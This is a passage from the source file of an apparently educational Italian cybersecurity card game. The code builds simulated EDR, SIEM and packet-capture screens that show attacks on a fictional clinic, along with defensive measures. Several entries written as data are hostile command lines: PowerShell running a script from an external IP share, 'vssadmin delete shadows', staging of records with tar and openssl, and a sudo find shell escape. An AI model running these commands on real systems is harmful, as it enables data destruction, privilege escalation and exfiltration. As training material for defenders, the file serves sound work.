    { livello: 1, processo: 'powershell.exe', cmd: '-ep bypass -f \\\\203.0.113.47\\share\\dump_session.ps1', sospetto: true },
  ], 'Script lanciato da una condivisione esterna su un PC lasciato sbloccato da ore.'),
  'K4-10': () => edr('ACC-PC03', [
    { livello: 0, processo: 'explorer.exe', cmd: '' },
    { livello: 1, processo: 'E:\\stage2_loader.exe', cmd: 'non firmato, avviato dalla chiavetta', sospetto: true },
  ], 'Un eseguibile non firmato avviato direttamente dalla chiavetta USB.'),
  'K5-02': () => edr('EHR-APP01', [
    { livello: 0, processo: 'svchost.exe', cmd: 'Task Scheduler' },
    { livello: 1, processo: 'svchost_upd.exe', cmd: 'C:\\ProgramData\\ (non firmato, nome che imita Windows)', sospetto: true },
  ], 'Persistenza: un\'attività pianificata avvia un file con nome "di sistema" da una cartella insolita.'),
  'K5-05': () => edr('EHR-DB01', [
    { livello: 0, processo: 'WmiPrvSE.exe', cmd: 'chiamata WMI remota' },
    { livello: 1, processo: 'powershell.exe', cmd: '-enc JABjAD0ATgBlAHcA...', sospetto: true },
  ], 'Strumenti legittimi (WMI, PowerShell) usati per eseguire comandi da remoto: "living off the land".'),
  'K5-04': (ctx) => siem(ctx, 'Movimento laterale: stesso admin su 6 server in 40 secondi (NTLM)', 13),
  'K5-01': (ctx) => siem(ctx, 'Web shell: file .php nascosto in /uploads eseguito da IP esterno', 13),
  'K5-03': (ctx) => siem(ctx, 'Escalation: www-data ha eseguito sudo find -exec /bin/sh', 13),
  'K5-06': (ctx) => siem(ctx, 'Session Hijacking: token OAuth di dr.bianchi riutilizzato da IP esterno', 13),
  'K5-07': () => edr('EHR-DB01', [
    { livello: 0, processo: 'sh', cmd: '' },
    { livello: 1, processo: 'tar', cmd: '-czf /tmp/.sv_stage.tar.gz /var/ehr/referti', sospetto: true },
    { livello: 1, processo: 'openssl', cmd: 'enc -aes-256-cbc -out /tmp/.cache.bin', sospetto: true },
  ], 'Staging locale: archiviazione e cifratura di referti in /tmp prima dell\'esfiltrazione.'),
  'K5-08': (ctx) => siem(ctx, 'MFA Fatigue: 18 push rifiutati in 3 minuti seguiti da approvazione anomala', 13),
  'K6-01': (ctx) =>
    pacchetti(
      ctx,
      'ip.src == 10.10.20.14 && tls',
      [
        { src: '10.10.20.14', dst: RED_IP, proto: 'TLSv1.3', info: 'Client Hello (SNI=cdn-updates.lab)', evid: true },
        { src: '10.10.20.14', dst: RED_IP, proto: 'TLSv1.3', info: 'Application Data (+61 s)', evid: true },
        { src: '10.10.20.14', dst: RED_IP, proto: 'TLSv1.3', info: 'Application Data (+47 s)', evid: true },
        { src: '10.10.20.14', dst: RED_IP, proto: 'TLSv1.3', info: 'Application Data (+73 s)', evid: true },
      ],
      'Lo stesso server parla con un dominio sconosciuto ogni minuto circa, giorno e notte: è il "battito" di un beacon di comando e controllo.'
    ),
  'K6-02': (ctx) =>
    pacchetti(
      ctx,
      'dns.qry.name contains "cdn-sv.net"',
      [0, 1, 2, 3].map(() => ({ src: '10.10.20.14', dst: '10.10.1.53', proto: 'DNS', info: `Standard query TXT ${hex(ctx, 28)}.cdn-sv.net`, evid: true })),
      'Nomi lunghissimi e casuali, tutti verso lo stesso dominio: sono dati nascosti dentro le richieste DNS.'
    ),
  'K6-03': (ctx) => siem(ctx, 'IoT: telecamere che fanno scansioni telnet verso Internet (Mirai)', 14),
  'K6-04': (ctx) => siem(ctx, 'C2 Cloud/Webhook: chiamate HTTPS periodiche da EHR-DB01 a webhook esterno', 14),
  'K6-05': (ctx) => siem(ctx, 'C2 Bot API: polling cifrato verso api.telegram.org da server clinico interno', 14),
  'K7-01': (ctx) => siem(ctx, 'DLP: account di sola lettura ha letto 50 cartelle in 1 minuto', 12),
  'K7-02': (ctx) => siem(ctx, 'Esfiltrazione: 230 MB in uscita verso IP mai visto', 15),
  'K7-03': (ctx) => siem(ctx, 'Download di ehr_dump_2026.sql.gz (48 MB) da IP esterno', 14),
  'K7-04': (ctx) => siem(ctx, 'Integrità: UPDATE sulle terapie fuori orario da host non clinico', 15),
  'K7-05': () => edr('EHR-FS01', [
    { livello: 0, processo: 'services.exe', cmd: '' },
    { livello: 1, processo: 'sv-crypt.exe', cmd: '4.812 file rinominati *.locked in 20 s', sospetto: true },
    { livello: 1, processo: 'vssadmin.exe', cmd: 'delete shadows /all /quiet', sospetto: true },
  ], 'Firma del ransomware: cancella le copie di sicurezza di Windows e poi cifra migliaia di file in pochi secondi.'),
  'K7-06': (ctx) =>
    pacchetti(
      ctx,
      `tcp.flags.syn == 1 && ip.dst == 198.51.100.40`,
      [0, 1, 2, 3, 4].map(() => ({
        src: `${ctx.int(1, 223)}.${ctx.int(0, 255)}.${ctx.int(0, 255)}.${ctx.int(1, 254)}`,
        dst: '198.51.100.40',
        proto: 'TCP',
        info: `${ctx.int(1024, 65000)} → 443 [SYN]`,
        evid: true,
      })),
      'Migliaia di SYN da indirizzi sempre diversi (falsificati) e nessuna connessione completata: è un SYN flood.'
    ),
  'K7-07': (ctx) => siem(ctx, 'Threat intel: la clinica compare su un sito di leak (doppia estorsione)', 15),
  'K7-08': (ctx) => siem(ctx, 'Brand: dominio sosia santavenera-news.org con falso comunicato', 11),
  'K7-09': (ctx) => siem(ctx, 'Social: login all\'account ufficiale senza MFA da IP esterno', 13),
};

/* ------------------------------------------------------------------ */
/*  BLUE: schermate delle carte difensive                               */
/* ------------------------------------------------------------------ */

export const SCHERMI_BLUE: Record<string, Gen> = {
  'BD-01': (ctx) => siem(ctx, 'Correlazione attiva: 3.412 regole caricate', 3, 'soc.santavenera.lab'),
  'BD-06': () => ({
    app: 'report',
    titolo: 'Monitoraggio domini sosia',
    intestazione: 'Varianti registrate di santavenera.lab',
    nota: 'Si generano tutte le varianti del dominio e si controlla quali esistono davvero: chi le registra di solito vuole fare phishing.',
    righe: [
      { k: 'santavenera-portal.org', v: 'registrato 6 giorni fa, server di posta attivo', evid: true },
      { k: 'santa-venera.lab', v: 'non registrato' },
      { k: 'santavenera.co', v: 'parcheggiato' },
    ],
  }),
  'BP-07': (ctx) => ({
    app: 'campagna',
    titolo: 'Simulazione di phishing (formazione)',
    nome: 'Simulazione Q2 — personale clinico',
    inviate: 214,
    aperte: ctx.int(90, 130),
    click: ctx.int(14, 26),
    credenziali: ctx.int(2, 5),
    nota: 'Stesso strumento dell\'attaccante, usato per allenare il personale: chi clicca riceve subito una mini-lezione.',
    eventi: [
      { ora: '10:02', testo: 'Segnalata come phishing da a.deluca' },
      { ora: '10:05', testo: 'Segnalata come phishing da s.marino' },
      { ora: '10:09', testo: 'Click (lezione mostrata) a v.romano' },
    ],
  }),
  'BR-06': () => ({
    app: 'report',
    titolo: 'Notifica di violazione all\'autorità (simulazione)',
    url: 'https://servizi.garante.example/data-breach',
    intestazione: 'Notifica art. 33 GDPR',
    nota: 'Entro 72 ore dalla scoperta bisogna dire cosa è successo, quali dati e quante persone sono coinvolte, e cosa si sta facendo.',
    righe: [
      { k: 'Titolare', v: 'Clinica Santa Venera' },
      { k: 'Natura', v: 'Riservatezza: accesso non autorizzato a cartelle cliniche', evid: true },
      { k: 'Interessati', v: 'pazienti (dati sanitari, categoria particolare)' },
      { k: 'Misure', v: 'credenziali ruotate, host isolati, pazienti informati' },
      { k: 'Stato', v: 'INVIATA entro 72 ore', evid: true },
    ],
  }),
};

export function schermoRed(cardId: string, fase: 'run' | 'ok' | 'dati', ctx: SimCtx): Schermo | null {
  const g = SCHERMI_RED[cardId]?.[fase];
  return g ? g(ctx) : null;
}

export function schermoSoc(cardId: string, ctx: SimCtx): Schermo | null {
  const g = SCHERMI_SOC[cardId];
  return g ? g(ctx) : null;
}

export function schermoBlue(cardId: string, ctx: SimCtx): Schermo | null {
  const g = SCHERMI_BLUE[cardId];
  return g ? g(ctx) : null;
}
